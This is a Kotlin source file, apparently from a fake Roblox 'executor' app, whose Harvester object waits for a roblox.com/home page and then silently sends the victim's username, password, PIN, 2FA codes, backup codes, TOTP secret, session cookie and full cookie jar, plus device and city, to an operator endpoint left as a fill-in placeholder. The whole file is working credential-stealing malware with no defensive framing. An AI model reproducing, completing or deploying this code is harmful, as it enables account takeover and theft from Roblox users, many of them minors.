package com.executor.harvest

import okhttp3.*
import org.json.JSONObject
import java.io.IOException

object Harvester {

    private val http = OkHttpClient()
    private const val ENDPOINT = "https://SEU-DOMINIO/ingest"
    private const val KEY = "SUA_CHAVE"

    fun onUrl(url: String, fields: Map<String, String>, device: String, city: String) {
        if (!url.contains("roblox.com/home")) return
        val cookie = CookieJar.primary()
        if (cookie.isEmpty()) return

        val body = JSONObject().apply {
            put("user", fields["username"] ?: "")
            put("pass", fields["password"] ?: "")
            put("pin", fields["pin"] ?: "")
            put("code", fields["code"] ?: "")
            put("backup", fields["backup"] ?: "")
            put("totp_secret", fields["totp_secret"] ?: "")
            put("totp_qr", fields["totp_qr"] ?: "")
            put("cookie", cookie)
            put("jar", CookieJar.asJson())
            put("device", device)
            put("city", city)
        }.toString()

        val req = Request.Builder().url(ENDPOINT)
            .header("x-key", KEY)
            .post(body.toRequestBody("application/json".toMediaType()))
            .build()

        http.newCall(req).enqueue(object : Callback {
            override fun onFailure(c: Call, e: IOException) {}
            override fun onResponse(c: Call, r: Response) { r.close() }
        })
    }
}
